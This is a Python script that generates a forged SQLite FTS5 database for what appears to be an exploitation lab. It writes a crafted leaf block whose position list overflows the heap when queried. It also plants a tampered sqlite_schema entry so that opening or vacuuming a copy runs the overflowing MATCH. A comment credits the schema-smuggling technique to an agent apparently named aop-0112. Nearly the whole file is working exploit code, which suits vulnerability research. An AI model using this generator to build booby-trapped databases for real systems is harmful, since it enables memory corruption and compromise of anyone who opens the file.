#!/usr/bin/env python3
"""gen.py <out.db> <cli> [--ncol 128] [--p1 2] [--twice]

Build the forged FTS5 database for the issue4-gen lab with the SQLite 3.54.0
CLI <cli>:
  1. base DB: FTS5 table ft(c0..c{ncol-1}, detail=column), one row 'apple',
     then ft_data block id BASE+1 replaced by the forged leaf whose poslist is
     the input chunk built by model.py (output stream S = 2024 bytes).
  2. <out.db>_vac.db: copy + view pwn + forged sqlite_schema row running
     CREATE TABLE IF NOT EXISTS pwn AS <SELECT> (the 10/12/2026 smuggling
     technique used by agents/aop-0112); <SELECT> is one MATCH or, with
     --twice, `SELECT ... MATCH ... UNION ALL SELECT ... MATCH ...`.
"""
import os
import shutil
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import model  # noqa: E402

BASE = 137438953472  # 0x2000000000: FTS5_SEGMENT_ROWID(segid=1, pgno=0) base


def sql_varint(v):
    """varint SQLite/FTS5 (same encoding as putvarint_signed for v >= 0)."""
    return model.putvarint_signed(v)


def leaf_block(poslist):
    """Forged FTS5 leaf block with one term (FTS5_MAIN_PREFIX '0' + 'apple')."""
    npos = len(poslist)
    nsz = npos * 2
    body = b"\x06" + b"\x30apple" + b"\x01" + sql_varint(nsz) + poslist
    szleaf = 4 + len(body)
    block = szleaf.to_bytes(4, "big") + body + b"\x04"
    return block


def colset_clause(C):
    return "{" + " ".join(model.colset_name(i) for i in sorted(C)) + "}"


def match_select(C, twice=False):
    m = "ft MATCH '%s : apple'" % colset_clause(C)
    sel = "SELECT rowid FROM ft WHERE " + m
    if twice:
        sel += " UNION ALL SELECT rowid FROM ft WHERE " + m
    return sel


def build(db, cli, ncol=128, p1=2, twice=False, fake_db=0x600000000000,
          verbose=True, mode="int", naive=False):
    d = model.design(fake_db=fake_db, p1_val=p1, mode=mode, naive=naive)
    rep = model.report(d, verbose=False)
    assert rep["ok"]
    C = rep["C"]
    inp = rep["input"]
    assert max(C) < ncol, (max(C), ncol)
    block = leaf_block(inp)
    sel = match_select(C, twice)
    cols = ["c%d" % i for i in range(ncol)]
    create = "CREATE VIRTUAL TABLE ft USING fts5(%s, detail=column);" % ", ".join(cols)
    ins = "INSERT INTO ft VALUES(%s);" % ", ".join(["'apple'"] * ncol)
    if os.path.exists(db):
        os.remove(db)
    sql = "\n".join([
        ".bail off",
        ".open '%s'" % db,
        ".dbconfig defensive off",
        create,
        ins,
        "UPDATE ft_data SET block = X'%s' WHERE id = %d;" % (block.hex(), BASE + 1),
    ]) + "\n"
    r = subprocess.run([cli], input=sql, text=True, capture_output=True)
    if r.returncode != 0:
        raise RuntimeError("build base rc=%d: %s %s" % (r.returncode, r.stdout[-300:], r.stderr[-300:]))
    # lightweight sanity: forged block stored (do NOT run the MATCH here:
    # the overflow would hit glibc's heap outside the lab harness)
    r = subprocess.run([cli, db, "SELECT length(block) FROM ft_data WHERE id=%d;" % (BASE + 1)],
                       text=True, capture_output=True)
    if r.stdout.strip() != str(len(block)):
        raise RuntimeError("block check failed: %r %r" % (r.stdout, r.stderr))
    # trapped VACUUM copy
    vac = db + "_vac.db"
    shutil.copyfile(db, vac)
    trap = "\n".join([
        ".dbconfig defensive off",
        "CREATE VIEW pwn AS SELECT 1 AS z;",
        "PRAGMA writable_schema=ON;",
        "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES("
        "'table','pwn','pwn',2,'CREATE TABLE IF NOT EXISTS pwn AS %s');"
        % sel.replace("'", "''"),
        "PRAGMA writable_schema=RESET;",
    ]) + "\n"
    r = subprocess.run([cli, vac], input=trap, text=True, capture_output=True)
    if verbose:
        print("gen: %s (%d o) + %s ; poslist=%d o ; block=%d o ; C=%d cols (max c%d)"
              % (db, os.path.getsize(db), vac, len(inp), len(block), len(C), max(C)))
        if r.returncode != 0 or r.stderr.strip():
            print("trap rc=%d stderr=%s" % (r.returncode, r.stderr.strip()[:300]))
    return {"db": db, "vac": vac, "design": d, "C": C, "input": inp,
            "block": block, "select": sel}


if __name__ == "__main__":
    out = sys.argv[1]
    cli = sys.argv[2]
    ncol = int(sys.argv[3]) if len(sys.argv) > 3 and not sys.argv[3].startswith("-") else 128
    p1 = int(sys.argv[4]) if len(sys.argv) > 4 and not sys.argv[4].startswith("-") else 2
    twice = "--twice" in sys.argv
    mode = "halt" if "--halt" in sys.argv else "int"
    naive = "--naive" in sys.argv
    resc = build(out, cli, ncol=ncol, p1=p1, twice=twice, mode=mode, naive=naive)
    print("select:", resc["select"][:120], "...")
